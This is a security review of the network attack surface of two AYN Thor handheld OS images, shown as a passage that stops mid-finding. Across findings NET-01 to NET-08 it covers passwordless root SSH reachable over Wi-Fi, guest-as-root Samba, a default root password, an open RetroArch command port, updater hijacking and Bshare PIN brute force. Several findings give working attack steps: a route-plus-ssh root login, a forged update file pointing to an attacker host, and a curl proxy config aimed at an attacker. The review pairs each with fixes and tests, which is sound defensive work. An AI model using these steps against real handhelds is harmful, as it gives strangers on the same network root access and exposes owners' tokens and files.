# Review 13: the network attack surface of both AYN Thor images (AREA NET)

Scope: what a device on the same Wi-Fi (a café, a school) can reach and do on each Thor image.
- **Buildroot image**: `buildroot/configs/banana_thor_defconfig` plus the `system/rootfs` overlay, BusyBox init (`etc/init.d/rcS`),
  `etc/banana/hw/thor.conf`.
- **ROCKNIX image**: ROCKNIX at the pin `rocknix/ROCKNIX` (`4fc79d7`) plus `rocknix/packages/ui/banana-frontend` and the
  libexec scripts that `tools/rocknix-banana.sh:37-40` and `tools/rocknix-sideload.sh:54-57` ship. `hw.conf` sets
  `HW_SERVICES=systemd`, so `ssh`, `share` and `usb-debug` switch ROCKNIX's own services. I read ROCKNIX's files at the pin from a
  partial clone of `github.com/ROCKNIX/distribution`. The paths I quote below are relative to `projects/ROCKNIX/packages/`
  in that repository.

Earlier findings that this report does **not** repeat: LIB-01 (Bshare length parsing), LIB-10 (RomM token sent to a cover
host), SYS-02 (USB debugging gives root over the cable), SYS-08 (beta password sent to asset hosts), SYS-09 (`.beta` readable
and `authorized_keys` writable over SMB), EXT-02/03 (Store), AUX-03 (Steam token and DepotDownloader over SMB), and
verify-11's note that ROCKNIX's Samba exports `/storage/.config`. Findings below that build on one of these name it.

Defaults that matter here (`ui/src/settings_defaults.cpp:108-132`): `share` off, `ssh` off, `share_login` "password",
`bshare_receive` off, `homesync_auto` off, `update_daily` off. On the Thor, `HW_USB_DEBUG=yes` (`thor.conf:82`, and
`rocknix/.../hw-thor.conf`), and there is no `usb_debug` line in the default `settings.conf`. USB debugging is therefore **on**
on both images.

---

### NET-01: Buildroot Thor: the "cable only" passwordless root SSH of USB debugging can be reached from the Wi-Fi network
- Severity: critical
- Location: system/rootfs/usr/libexec/banana/usb-debug:117-122 (the dropbear line), :116 (`ifconfig usb0 $IP`),
  system/rootfs/etc/init.d/rcS:138, system/rootfs/etc/banana/hw/thor.conf:82,
  buildroot/board/rgds/linux-banana.fragment:49 (`# CONFIG_NETFILTER is not set`, also applied to the Thor)
- Problem: SYS-02 treats USB debugging as a risk for someone holding a cable. But the network half of it is reachable by
  anyone on the same Wi-Fi, with no cable plugged in. `usb-debug up` runs at every boot (rcS:138). It gives `usb0` the address
  10.55.0.1 and starts `dropbear -R -B -p 10.55.0.1:22`. `-B` allows blank-password logins, and Buildroot's root has an
  empty password (`root::::::::` in Buildroot 2026.02.3's skeleton `etc/shadow`; the defconfig sets no
  `BR2_TARGET_GENERIC_ROOT_PASSWD`). Binding to 10.55.0.1 does not keep the server on the cable. Linux uses the weak host
  model for IPv4: a local address is accepted on **any** interface. It stays local while `usb0` is administratively up, even
  with no carrier, so an unplugged cable changes nothing. `rp_filter` doesn't help, because the attacker's source address
  really is on wlan0's subnet. The Thor kernel has no netfilter (the RG DS fragment turns it off), so nothing filters by
  interface.
  Attack: from any laptop on the café's Wi-Fi, run `ip route add 10.55.0.1 via <handheld's Wi-Fi address>`, then
  `ssh root@10.55.0.1` with an empty password. That gives a root shell on every Buildroot Thor that hasn't set
  `usb_debug = off`. The handheld's Wi-Fi address is easy to find (an ARP scan, or Bshare's multicast announcement).
- Evidence: the script:
  ```sh
  ifconfig usb0 $IP netmask 255.255.255.0 up 2>/dev/null
  ...
  # (its own host key, made on the spot; root with no password, on this cable's address only)
  dropbear -R -B -p $IP:22 -P "$RUN/usb-debug.dropbear.pid" -r "$RUN/usb-debug-ssh/host_key" ...
  ```
  Reproduced on this review host with network namespaces. The "handheld" namespace had `vd` = 192.168.50.10 standing in for
  wlan0, and a veth `usb0` = 10.55.0.1 whose peer was elsewhere, so `usb0` showed `NO-CARRIER ... LOWERLAYERDOWN`, as with
  an unplugged cable. A listener there was bound to 10.55.0.1 only. The "attacker" namespace (192.168.50.66) added
  `route 10.55.0.1 via 192.168.50.10`:
  ```
  10: usb0@if9: <NO-CARRIER,BROADCAST,MULTICAST,UP> ... state LOWERLAYERDOWN
  device: accepted from ('192.168.50.66', 52410)
  attacker got: b'root shell here\n'
  --- with rp_filter=1
  attacker connected
  ```
- Fix: two parts, and both are needed.
  1. SYS-02's fix: make USB debugging opt-in (`usb_debug = on`), so release images don't run it at all.
  2. When it is on, accept SSH only from the cable's own clients. With no netfilter, the simplest gate is BusyBox
     `tcpsvd`. It sets `TCPREMOTEIP` for each connection. A spoofed 10.55.0.x source from wlan0 can't complete the
     handshake, because the SYN-ACK is routed out of `usb0`. `rp_filter=1` then also drops those SYNs.
  ```diff
  --- a/buildroot/board/rgds/busybox.fragment
  +# usb-debug: SSH on the cable from the cable's clients only (TCPREMOTEIP)
  +CONFIG_TCPSVD=y
  --- a/system/rootfs/etc/sysctl.d/banana.conf
  +# a packet from an address that routes out of another interface is dropped (usb-debug's 10.55.0.0/24 from Wi-Fi)
  +net.ipv4.conf.all.rp_filter = 1
  +net.ipv4.conf.default.rp_filter = 1
  --- a/system/rootfs/usr/libexec/banana/usb-debug
  -    if command -v dropbear >/dev/null 2>&1; then
  -        mkdir -p "$RUN/usb-debug-ssh"
  -        # (its own host key, made on the spot; root with no password, on this cable's address only)
  -        dropbear -R -B -p $IP:22 -P "$RUN/usb-debug.dropbear.pid" -r "$RUN/usb-debug-ssh/host_key" 2>> "$LOG" || dropbear -R -B -p $IP:22 -P "$RUN/usb-debug.dropbear.pid" 2>> "$LOG"
  -    fi
  +    if command -v dropbear >/dev/null 2>&1 && command -v tcpsvd >/dev/null 2>&1; then
  +        mkdir -p "$RUN/usb-debug-ssh"
  +        [ -s "$RUN/usb-debug-ssh/host_key" ] || dropbearkey -t ed25519 -f "$RUN/usb-debug-ssh/host_key" >/dev/null 2>&1
  +        # root with no password, for the cable's clients only: Linux takes a packet for 10.55.0.1 on any interface
  +        # (Wi-Fi too), so the session checks where it came from (no -E: tcpsvd sets TCPREMOTEIP)
  +        tcpsvd $IP 22 "$0" ssh-session 2>> "$LOG" &
  +        echo $! > "$RUN/usb-debug.tcpsvd.pid"
  +    fi
  @@ the case list
  +ssh-session)
  +    case $TCPREMOTEIP in 10.55.0.[2-6]) exec dropbear -i -B -r "$RUN/usb-debug-ssh/host_key" ;; esac
  +    exit 1 ;;
  ```
  `down()` already kills every `$RUN/usb-debug.*.pid`. The ksmbd share is reachable over usb0 too, but that is the same as
  over Wi-Fi and needs its own login.
  Alternative: add `CONFIG_NETFILTER=y CONFIG_NF_TABLES=y CONFIG_NF_TABLES_INET=y CONFIG_NFT_REJECT=y` to `linux-thor.fragment`,
  add `BR2_PACKAGE_NFTABLES=y`, and have `usb-debug up` add `ip daddr 10.55.0.0/24 iifname != "usb0" drop`. That costs a
  kernel and package change.
- Verify: on the Thor with Wi-Fi joined and no cable: from a laptop on the same Wi-Fi run
  `sudo ip route add 10.55.0.1 via <thor-ip>; ssh -o ConnectTimeout=5 root@10.55.0.1`. Before the fix, this gives a root
  shell. After the fix, the connection is closed at once. With the cable plugged in, `ssh root@10.55.0.1` from the computer
  still works with no password. `sh system/tests/usb-debug-test.sh` must still pass. Update its expectations for the
  tcpsvd line (`BANANA_USB_DRY` returns before the network part, so they may not change).
- Needs hardware: yes (the host netns reproduction covers the kernel behaviour)

### NET-02: ROCKNIX: "File sharing: On" opens ROCKNIX's guest-as-root Samba, and any LAN device can then run code as root at the next boot; the menu says a name and password protect it
- Severity: critical (whenever File sharing is on; off by default)
- Location: system/rootfs/usr/libexec/banana/share:21-26 (the `HW_SERVICES=systemd` branch); ui/src/settings.cpp:953-957,
  2937-2947 (the help texts); ROCKNIX `network/samba/config/smb.conf` (installed as `/storage/.config/smb.conf`,
  `network/samba/package.mk:166-172`); `sysutils/autostart/sources/autostart` ("Run custom start scripts");
  `sysutils/busybox/scripts/init:619-791` (`check_update`)
- Problem: on ROCKNIX, `share up` only runs `set_setting samba.enabled 1; systemctl restart nmbd smbd`. ROCKNIX's
  `smb.conf` then applies: `map to guest = Bad User`, `guest account = root`, and every share `public = yes`,
  `writeable = yes`. The shares are `[config] /storage/.config` (with `follow symlinks`/`wide links`), `[update] /storage/.update`,
  `[games-roms]`, `[logs] /var/log` and `[themes]`. Verify-11 noted that `[config]` exposes the menu's data. The worse problem
  is that it is a **root code-execution** primitive that needs no password:
  - `/storage/.config/autostart/*` is run as root by ROCKNIX's autostart at every boot. The sideload kit itself installs
    `099-banana` there (`tools/rocknix-sideload.sh:91`). `/storage/.config/system.d/` (systemd units) and
    `/storage/.config/profile.d/` (sourced by `/etc/profile`) are in the same share.
  - `[update]`: any `*.tar` (or `.img`) dropped in `/storage/.update` is flashed by ROCKNIX's init at the next boot. Its only
    checks are `.md5` files that ship inside the same tar.
  - `/storage/.config/smb.conf` itself is in `[config]`, so the attacker can rewrite the share's own configuration.

  An unknown user name maps to guest (`Bad User`), so any login "works". On ROCKNIX the menu shows the Buildroot texts:
  "Sharing login: Name and password", and "Name banana, password linux". The owner therefore believes a password protects the
  share when it doesn't. The shown path `\\<address>\banana` also doesn't exist there. ROCKNIX's `root.password` defaults to
  `rocknix` (`rocknix/config/system/configs/system.cfg:153`), and `/storage/.config/system/configs/system.cfg` holds it in
  clear, also inside `[config]`.
- Evidence: from ROCKNIX's `smb.conf`:
  ```
  map to guest = Bad User
  guest account = root
  [config]
    path = /storage/.config
    public = yes
    writeable = yes
  [update]
    path = /storage/.update
    public = yes
    writeable = yes
  ```
  From autostart: `for script in /storage/.config/autostart/*; do ... ${script} 2>&1 >>${BOOTLOG}; done`.
- Fix: on ROCKNIX, have Banana's `share` script own the Samba configuration (the live file is `/storage/.config/smb.conf`,
  which ROCKNIX treats as user-editable). Export only what the Buildroot share exports, with the same login and veto list.
  Keep ROCKNIX's original once, so it can be restored on uninstall:
  ```sh
  if [ "$HW_SERVICES" = systemd ]; then
      SMB=${BANANA_SMB_CONF:-/storage/.config/smb.conf}
      write_conf() {
          [ -f "$SMB.rocknix" ] || cp "$SMB" "$SMB.rocknix" 2>/dev/null
          login=$(sed -n 's/^ *share_login *= *//p' ${BANANA_DATA:-/data/banana}/settings.conf 2>/dev/null | tail -n 1)
          u=$(acct smb_user); case $u in ''|*[!A-Za-z0-9._-]*) u=banana ;; esac
          p=$(acct smb_password); [ -n "$p" ] || p=linux
          { printf '# written by BananaOS (usr/libexec/banana/share); ROCKNIX'\''s own is %s.rocknix\n[global]\n' "$SMB"
            printf '  server string = Banana\n  security = user\n  passdb backend = smbpasswd\n'
            printf '  smb passwd file = /storage/.cache/samba/smbpasswd\n  username map = /run/samba/banana.map\n'
            printf '  unix extensions = no\n  follow symlinks = no\n  wide links = no\n  load printers = no\n'
            if [ "$login" = guest ]; then printf '  map to guest = Bad User\n  guest account = root\n'
            else printf '  map to guest = Never\n'; fi
            for s in "banana /storage/.config/banana-data" "roms /storage/roms"; do
                printf '[%s]\n  path = %s\n  writeable = yes\n  force user = root\n  hide dot files = yes\n' ${s}
                [ "$login" = guest ] && printf '  guest ok = yes\n' || printf '  valid users = root\n'
                printf '  veto files = /*host_key_ed25519/*accounts.conf/*ra.token/*wifi.conf/*nas.conf/*nas.key/*.beta/*authorized_keys/*account.config/\n'
            done; } > "$SMB.new" && mv -f "$SMB.new" "$SMB"
          # the login the menu shows: the client's name <u> is root here (Samba needs a Unix user), with <p>
          mkdir -p /run/samba /storage/.cache/samba; echo "root = $u" > /run/samba/banana.map
          printf '%s\n%s\n' "$p" "$p" | smbpasswd -s -a root >/dev/null 2>&1
      }
      case $1 in
      up|restart) write_conf; setting samba.enabled 1; systemctl restart nmbd smbd ;;
      ...
  ```
  Also call `share restart` from `rocknix/packages/ui/banana-frontend/sources/099-banana-frontend` (and the sideload's
  `099-banana`) when `get_setting samba.enabled` is 1. A `smb.conf` that ROCKNIX's UI left from before is then replaced at
  boot. Samba's `veto files` matches names, not paths, so the AUX-03 path patterns don't apply. Move the Steam home as
  verify-11 says.
  Caveat: ROCKNIX's `setrootpass` also writes root's smbpasswd entry (SSH, Samba and Syncthing share one password). After
  this change, the menu's share password replaces it for SMB until ROCKNIX's 007-rootpw runs again at the next boot. Either
  call `share restart` after 007-rootpw (099 runs later, which is fine) or write a separate passdb file.
- Verify: on the ROCKNIX Thor with File sharing on, from a laptop run `smbclient -L //<thor> -N`. Only `banana` and `roms` are
  listed, and the anonymous login is refused. `smbclient //<thor>/config -N` fails. `smbclient //<thor>/banana -U banana%linux -c ls`
  works. `smbclient //<thor>/banana -U banana%linux -c 'get banana/accounts.conf -'` fails. Then set Sharing login to Guest:
  `-N` works and the menu's warning shows.
- Needs hardware: yes (or a ROCKNIX build in QEMU)

### NET-03: ROCKNIX: "SSH: On" gives root over Wi-Fi with ROCKNIX's well-known password `rocknix`; the menu says "public keys ... (no passwords)", and the switch takes effect only after a restart
- Severity: high (whenever SSH is on; off by default)
- Location: system/rootfs/usr/libexec/banana/ssh:12-22; ui/src/settings.cpp:958-959, 2896-2898; ROCKNIX
  `network/openssh/package.mk` (`PermitRootLogin yes`, `StrictModes no`, password authentication left at OpenSSH's default
  "yes"), `network/openssh/system.d/sshd.socket` (`ListenStream=22`), `rocknix/config/system/configs/system.cfg:153`
  (`root.password=rocknix`), `rocknix/autostart/007-rootpw`, `rocknix/autostart/099-networkservices`
- Problem: on ROCKNIX, `ssh up` copies the card's keys to `/storage/.ssh` and starts ROCKNIX's OpenSSH. That server takes
  root **passwords** on every interface, and the password is `rocknix` unless the owner changed it in EmulationStation's
  settings. The menu replaces EmulationStation, has no row for that, and its help text says the opposite ("with the public
  keys in banana/ssh/authorized_keys on the card (no passwords)"). Anyone on the Wi-Fi can `ssh root@<thor>` with `rocknix`.
  Also, `systemctl start sshd` does nothing at first. `sshd.service` and `sshd.socket` are conditioned on
  `/storage/.cache/services/sshd.conf`, which only `099-networkservices` creates, at boot. `ssh up` doesn't create it, so the
  switch appears to fail until the next restart, and then sshd is on.
  USB debugging on ROCKNIX (`usb-debug:52`) starts the same sshd ("its root password"). Over ROCKNIX's USB network that is
  intended, but it is the same password-accepting sshd on Wi-Fi.
- Evidence: from `openssh/package.mk`: `sed -e "s|^#PermitRootLogin.*|PermitRootLogin yes|g" -e "s|^#StrictModes.*|StrictModes no|g"`.
  From `sshd.socket`: `ConditionPathExists=|/storage/.cache/services/sshd.conf` and `ListenStream=22`. From `system.cfg`:
  `root.password=rocknix`.
- Fix: keys only, as the menu promises, and a switch that works at once.
  1. Ship a drop-in in the banana-frontend package (and the sideload kit's root overlay is not enough, because sshd runs
     outside `banana-ns`, so the sideload must install it under `/storage/.config/system.d/sshd@.service.d/`):
     ```ini
     # /usr/lib/systemd/system/sshd@.service.d/banana.conf
     [Service]
     ExecStart=
     ExecStart=-/usr/sbin/sshd -i -o PasswordAuthentication=no -o KbdInteractiveAuthentication=no $SSH_ARGS
     ```
  2. In `ssh`'s systemd branch: `up)` add `mkdir -p /storage/.cache/services; touch /storage/.cache/services/sshd.conf`
     before `systemctl start sshd`. `down)` add `rm -f /storage/.cache/services/sshd.conf`.
  3. For USB debugging on ROCKNIX, the help text must then say that a key is needed. Alternatively, set a random root password
     once with ROCKNIX's `setrootpass "$(tr -dc a-z0-9 </dev/urandom | head -c 12)"` and show it on the SSH row. Never leave
     `rocknix`.
- Verify: on the ROCKNIX Thor, turn SSH on. `ssh -o PreferredAuthentications=password root@<thor>` must be refused with
  `Permission denied (publickey)` and no restart is needed. `ssh -i <key in banana/ssh/authorized_keys> root@<thor>` must work.
- Needs hardware: yes

### NET-04: RetroArch's network command port is open to the whole LAN during every ROCKNIX game: unauthenticated quit, state overwrite, memory writes, screen capture, and `LOAD_CORE` of any library path
- Severity: high
- Location: ROCKNIX `rocknix/sources/scripts/runemu.sh:303-309` (dual-screen devices); system/rootfs/usr/libexec/banana/run-rocknix:88-94;
  system/rootfs/usr/libexec/banana/ra-netcmd:27-28; RetroArch at ROCKNIX's pin `f726f0955afe` `command.c:358-389`
- Problem: on a dual-screen device, ROCKNIX's `runemu.sh` appends `network_cmd_enable = "true"` and `network_cmd_port = "55355"`
  so that Banana's game panel can drive RetroArch through `ra-netcmd`. `ra-netcmd` only ever talks to `127.0.0.1`. But
  RetroArch binds the UDP port on **all interfaces**: `network_cmd_bind_address` is empty by default. This RetroArch's own
  comment says: "Anyone on that network can then send LOAD_CORE or WRITE_CORE_RAM". There is no authentication. While any
  RetroArch game runs on the ROCKNIX Thor, a LAN device can send single UDP datagrams such as `QUIT`, `SAVE_STATE_SLOT n`
  (overwrites the owner's states), `SAVE_FILES` after `WRITE_CORE_MEMORY` (corrupts the in-game save), `GET_FRAME`
  (screenshots), `GET_LOG` and `SHOW_MSG`. `LOAD_CORE <path>` calls `libretro_get_system_info(path)`, which `dlopen`s an
  arbitrary file as root (RetroArch runs as root on ROCKNIX). Any way to get a `.so` onto the handheld turns this into root
  code execution: Bshare's Quick save drops other files into `banana/received/` (NET-07), or NET-02's share. This combines
  with NET-07 into a remote root chain that needs no user action when Quick save is on.
  The Buildroot image is not affected: its RetroArch takes commands on stdin (`run-retroarch`), and `etc/banana/retroarch.cfg`
  doesn't enable network commands.
- Evidence: from `runemu.sh`:
  ```sh
  if [ "${DEVICE_HAS_DUAL_SCREEN}" = "true" ]; then
    echo 'network_cmd_enable = "true"' >> "${RETROARCH_APPEND_CONFIG}"
    echo 'network_cmd_port = "55355"'  >> "${RETROARCH_APPEND_CONFIG}"
  ```
  From RetroArch `command.c`: `/* An empty bind address means every interface (NULL server -> AI_PASSIVE -> 0.0.0.0) ... users who only drive RetroArch from the same machine can set network_cmd_bind_address = "127.0.0.1". */`
- Fix: bind it to loopback. `runemu.sh` starts RetroArch with `--config /storage/.config/retroarch/retroarch.cfg --appendconfig /tmp/.retroarch.cfg`,
  and the append file doesn't set the bind address, so the main config's value is used. In `run-rocknix`, before `"$RUNEMU"`:
  ```sh
  # RetroArch's network commands (runemu.sh turns them on for the game panel) from this handheld only: by default it
  # listens on every interface, and anyone on the Wi-Fi could send QUIT, SAVE_STATE_SLOT or LOAD_CORE
  RACFG=/storage/.config/retroarch/retroarch.cfg
  if [ -f "$RACFG" ] && ! grep -q '^ *network_cmd_bind_address *= *"127.0.0.1"' "$RACFG"; then
      sed -i '/^ *network_cmd_bind_address *=/d' "$RACFG"
      echo 'network_cmd_bind_address = "127.0.0.1"' >> "$RACFG"
  fi
  ```
  Upstream it to ROCKNIX's `runemu.sh` too (`echo 'network_cmd_bind_address = "127.0.0.1"' >> "${RETROARCH_APPEND_CONFIG}"`)
  and drop the local line when the pin includes that. Also consider a RetroArch patch in `rocknix/patches/retroarch/` that
  refuses `LOAD_CORE`/`LOAD_CONTENT` over the network interface, because the panel never sends them.
- Verify: start a RetroArch game from the menu on the ROCKNIX Thor, then from a laptop run
  `echo -n VERSION | nc -u -w1 <thor> 55355`. Before the fix it prints a version. After the fix there is no answer.
  On the handheld, `ss -ulpn | grep 55355` shows `127.0.0.1:55355`. The game panel's save, load and companions still work
  (`rocknix/tests/gamepanel-sway.sh`).
- Needs hardware: yes (the test script covers the panel side)

### NET-05: Buildroot: the update download address and the beta channel's curl config are read from card files that the SMB share can write, so a LAN user with share access can install their own system image
- Severity: high (with File sharing on, using the default `banana`/`linux` login or Guest)
- Location: system/rootfs/usr/libexec/banana/update:49, 52, 108, 119, 318, 451, 468, 475; ui/src/settings.cpp:222-233;
  system/rootfs/usr/libexec/banana/share:52-63 (the share is `/data`, read-write, `force user = root`)
- Problem: two card files under `/data/banana/updates/` steer the updater. The share's veto list covers neither, and
  `hide dot files` only hides them from listings. Both are writable by name over SMB:
  1. `.check`: `download` takes `url=` and `sums=` from it (`field url`, `field sums`) and fetches both without checking
     scheme or host. The SHA-256 then only proves the package matches the attacker's own SHA256SUMS. The menu shows
     "`<latest>` available" straight from `.check`'s `state=newer` and `latest=` lines (settings.cpp:222-233). An attacker
     writes
     `state=newer\nlatest=0.9.9\ncurrent=<running>\nboard=thor\nfile=banana-thor-0.9.9.update.tar\nurl=http://<attacker>/p.tar\nsums=http://<attacker>/s.txt\nsize=<n>\nchannel=github`.
     The owner sees an update offered, taps Download and then Update, and the attacker's root filesystem is written to the
     other slot and booted.
  2. `.beta`: SYS-09 noted it is readable. It is also passed to curl as a **config file** (`-K $BETA`) for every check and
     download, and a curl config can carry any option. A non-empty `.beta` also turns the beta channel on (`[ -s "$BETA" ]`).
     Writing `proxy = "http://<attacker>:8080"` and `insecure` routes the feed, SHA256SUMS and package through the attacker
     with TLS checking off, which gives the same result as item 1 from the genuine release flow, and the daily check runs it
     unattended. Options such as `upload-file`/`url` can also send files the veto list hides (`accounts.conf`, `wifi.conf`,
     `nas.key`) to the attacker. I didn't test those option combinations.
  This builds on SYS-09 (same file, read side) and is a different path from AUX-03 (Steam downloader).
- Evidence: `field() { sed -n "s/^$1=//p" $CHECK ... }`; `F=$(field file); URL=$(field url); SUMS=$(field sums)`;
  `AUTH=; [ $CHANNEL = beta ] && AUTH="-K $BETA"`; `$CURL -fL $AUTH $BANANA_UPDATE_CURL -C - -o "$T" "$URL"`.
- Fix:
  ```sh
  # update: only BananaOS's own hosts, over HTTPS, for anything .check names (a card file the share can write)
  allowed() {
      case $1 in
      https://github.com/JorreFog/BananaLinux/releases/download/*) return 0 ;;
      esac
      [ $CHANNEL = beta ] && case $1 in "https://$(host_of "$BETA_FEED")/"*) return 0 ;; esac   # (host_of: SYS-08's)
      return 1
  }
  # download), after F/URL/SUMS are read:
  allowed "$URL" && allowed "$SUMS" || dfail "the check's download address isn't BananaOS's: Check for updates again"
  # and every curl of the feed, sums and package:
  CURL="curl -sS --proto =https --proto-redir =https --connect-timeout 20 --speed-limit 1024 --speed-time 60"
  ```
  For `.beta`, never hand curl a card file as config. Read one strictly-formed line and write a fresh config in `/run`:
  ```sh
  beta_auth() {   # the beta password's curl config in /run, from banana/updates/.beta's one user line, nothing else
      _l=$(grep -m1 -E '^user = "beta:([^"\\]|\\.)*"$' "$BETA") || return 1
      _t=$RUN/update-beta.auth; (umask 077; printf '%s\n' "$_l" > $_t) && echo "-K $_t"
  }
  AUTH=; [ $CHANNEL = beta ] && { AUTH=$(beta_auth) || { CHANNEL=github; SRC=GitHub; FEED=${BANANA_UPDATE_FEED:-https://api.github.com/repos/JorreFog/BananaLinux/releases?per_page=10}; }; }
  ```
  `beta-login` already writes exactly that line format. Also add `/*.beta/` to the veto line (SYS-09) and `/*.check/`. The
  `.check` veto is defence in depth, because the menu and the script read it, never the share.
- Verify: add cases to the update host test (`ui/tests/update-apply.sh` or the OTA test). (a) `.check` with `url=http://...`
  or another host: `update download` fails with the new message and fetches nothing (`BANANA_UPDATE_CURL="--trace-ascii f"`
  shows no request). (b) `.beta` with an added `proxy = ...` line: the trace shows no proxy, and `user` is the only option
  applied. (c) The normal GitHub and beta flows still pass.
- Needs hardware: no

### NET-06: Buildroot: anyone on the LAN gets root through the share's public default login (`banana`/`linux`); veto lists can't close this, a per-handheld password can
- Severity: high (with File sharing on and the login not changed)
- Location: system/rootfs/usr/libexec/banana/share:41-48, 73-76 (`p=linux`, `u=banana`), ui/src/settings.cpp:953-957
- Problem: the share exports all of `/data` read-write, `force user = root`. Earlier reports each closed one write path with a
  veto: SYS-09 (`authorized_keys`), AUX-03 (DepotDownloader, Steam token). More remain, and some can't be vetoed without
  breaking the share's purpose:
  - `roms/ports/*.sh`: run by `run-port` with `bash "$1"` as root when opened. The Ports shelf appears by itself once
    the folder holds a port.
  - `store/tiles/*.sh` (the Apps shelf, `run-store-app`).
  - `pc` games' `.pc` files (SYS-13).
  - `banana/updates/*.update.tar`, which the Update page offers as local packages.
  - `.check` and `.beta` (NET-05).
  - `bananads/`, `retroarch` configs, and others.

  So share write access is root code execution. The default login is the same on every handheld and is printed in the
  README, the settings help text and this repository, so "Name and password" (the default `share_login`) protects nothing
  against a LAN attacker. ksmbd also uses `server signing = auto` and no SMB3 encryption, so on an open café network the
  files travel in clear and the NTLMv2 exchange can be captured passively.
- Evidence: `p=$(acct smb_password); [ -n "$p" ] || p=linux`; `u=$(acct smb_user); case $u in ''|*[!A-Za-z0-9._-]*) u=banana ;; esac`;
  run-port:32 `setsid bash "$1" &`.
- Fix: make the default password unique to the handheld, and keep it where the menu shows it:
  ```sh
  # share up (native branch): no password chosen yet -> one made for this card and kept, shown in Settings
  p=$(acct smb_password)
  if [ -z "$p" ]; then
      p=$(tr -dc 'a-km-z2-9' < /dev/urandom | head -c 10)
      printf 'smb_password = %s\n' "$p" >> ${BANANA_DATA:-/data/banana}/accounts.conf
  fi
  ```
  `settings.cpp`'s `sharePassword()` already reads `accounts.conf`, so the share's help ("Name banana, password ...") shows
  the generated one. Change its fallback string from "linux" to "(made when sharing starts)". Also add
  `smb3 encryption = desired` (ksmbd-tools spells it `smb3 encryption = auto`). Check `ksmbd.conf(5)` for the build in use.
  Also in the help, add one line to the share row: "Anyone who can open the share can change what the handheld runs: share
  only on networks you trust."
- Verify: fresh card, File sharing on: `smbclient //<thor>/banana -U banana%linux -c ls` is refused (`NT_STATUS_LOGON_FAILURE`),
  and the password the Settings row shows works. A card whose `accounts.conf` already has `smb_password` keeps it.
- Needs hardware: no (any Buildroot board, or QEMU)

### NET-07: Bshare puts a received `.sh` into the Ports shelf (run as root when opened), with no prompt in Quick save mode; the 4-digit PIN can be brute-forced at LAN speed
- Severity: medium (Bshare receiving is off by default)
- Location: ui/src/bshare.cpp:332-371 (`gameFolders`), :566-617 (`prepareUpload`), :575-587 (PIN); ui/src/settings_bshare.cpp:553-564;
  system/rootfs/etc/banana/systems.conf:166-171 (`[ports] ext = sh`)
- Problem: `prepareUpload` sends a file with a single-system extension straight into that system's folder.
  `gameFolders()` maps `sh` to `ports`: `[ports]` has `ext = sh` as its first extension, and `[storeapps]` is excluded by its
  absolute folder. A sender can therefore drop `Pokemon Emerald.sh` into `/data/roms/ports/`. It shows on the Ports shelf
  and `run-port` runs it with bash as root when tapped. In "Quick save" (`bshare_receive = auto`) nothing asks. In "Ask",
  the prompt shows the sender's self-chosen alias and the first file name only. Every other extension goes to
  `banana/received/`, which on ROCKNIX is the `.so` drop for NET-04's `LOAD_CORE`.
  The Require PIN option makes a random **4-digit** PIN (`rd() % 10000`). `prepareUpload` compares it with no delay, no
  attempt limit and no lockout, and every request is its own thread. In Quick save mode 10,000 tries take seconds to
  minutes on a LAN. The PIN also travels in the clear (`?pin=` over plain HTTP).
  Smaller issues of the same kind:
  - `info.deviceModel` is written into `bshare-request` unsanitised (only `from` has tabs and newlines replaced). A
    newline in it adds lines such as `from\t<the owner's phone>` that the menu reads.
  - The `peers` map grows with every new fingerprint in a multicast packet and is never pruned. Each packet then rewrites
    the whole `/run/banana/bshare-peers` (O(n) per packet), which the menu watches.
- Evidence:
  ```cpp
  auto g = rf.name.find('/') == std::string::npos ? games.find(ext) : games.end();
  if (g != games.end()) { rf.dest = data + "/roms/" + g->second + "/" + rf.name; s->games = true; }
  ...
  std::string got = r.param("pin");
  if (got != myPin) { answer(r.fd, 401, ...); ... return; }
  ```
- Fix:
  1. Never route executable or launcher types by extension. In `gameFolders()`, skip them as zip/7z/rar are skipped:
     ```cpp
     if (b.first == "zip" || b.first == "7z" || b.first == "rar" || b.first == "app" ||
         b.first == "sh" || b.first == "pc" || b.first == "so" || b.first == "py") continue;	// (never as a game: banana/received)
     ```
     Received files keep mode 0644 (`fopen`), and `banana/received` is not a shelf.
  2. PIN: make it 6 digits by default (`%06u`, `rd() % 1000000`). After a wrong PIN, sleep 1 s in that request's thread, and
     count failures per source IP. After 5 failures, answer 429 to that IP for 10 minutes (a `std::map<std::string, std::pair<int,double>>`
     under `sessMu`).
  3. Sanitise `model` like `from` (replace `\t` and `\n` with spaces) before writing `bshare-request`.
  4. Cap `peers` at 64 entries: drop those older than 600 s in `notePeer`, then the oldest.
- Verify: extend `ui/tests/bshare-test.sh`. (a) A `prepare-upload` of `x.sh` with `bshare_receive = auto` lands in
  `banana/received/x.sh`, not `roms/ports`. (b) Six wrong PINs from one address, then the right one, gets 429. (c) A
  `deviceModel` of `"a\nfrom\tX"` leaves `bshare-request` with one `from` line. (d) 1,000 multicast fingerprints leave at
  most 64 lines in `bshare-peers`.
- Needs hardware: no

### NET-08: Home server auto-sync sends the RomM/Romhost token in clear to whatever answers at the paired address on any network
- Severity: medium (auto sync is opt-in)
- Location: ui/src/sync.cpp:643 (`Authorization: Bearer`), :1598-1660 (`discover`, `normUrl`: Romhost is always
  `http://<ip>:<port>`), :1776-1782 (`doSync --auto`); system/rootfs/usr/libexec/banana/wifi:115-117; ui/src/main.cpp:4108-4122
- Problem: a pairing stores `server` as found at home. That is typically `http://192.168.1.x:8092` (Romhost's UDP discovery
  always builds `http://`) or a LAN RomM. With "Auto sync: Leaving a game" or "And on Wi-Fi", banana-sync runs after every
  game, or 25 s after joining **any** Wi-Fi. It sends `Authorization: Bearer <token>` to that address. On a café or school
  network, the same private address is someone else's machine, or anyone can take it. They receive the token in clear and
  can answer as the server: serve ROM, save and state files into the card, or tell it to delete synced games (LIB-05).
  Nothing checks that the server is the one paired: `serverName` is not compared, there is no certificate pin for `https`
  with `homesync_tls = off`, and the Wi-Fi network isn't remembered. This differs from LIB-10, where the token goes to a
  cover host named in the manifest.
- Evidence: `virtual std::vector<std::string> auth() const { return { "Authorization: Bearer " + c.token }; }`;
  `std::string url = "http://" + std::string(inet_ntoa(from.sin_addr)) + ":" + ...`;
  wifi:117 `( sleep 25; ... banana-sync sync --auto wifi )`.
- Fix:
  1. At pairing, record where it was paired: the default gateway's MAC address (`ip neigh show $(ip route | awk '/^default/{print $3; exit}')`,
     or `/proc/net/arp`) into `Conf` as `net`. In `doSync`, when `autoWhy` is not empty, the `server` is `http://` or a private
     address, and the current gateway MAC differs, return 0 with `say("auto sync: not the home network")`. A manual "Sync now"
     still runs.
  2. Before sending the token, ask the server who it is without auth. Romhost's discovery or info answer carries a name/ID,
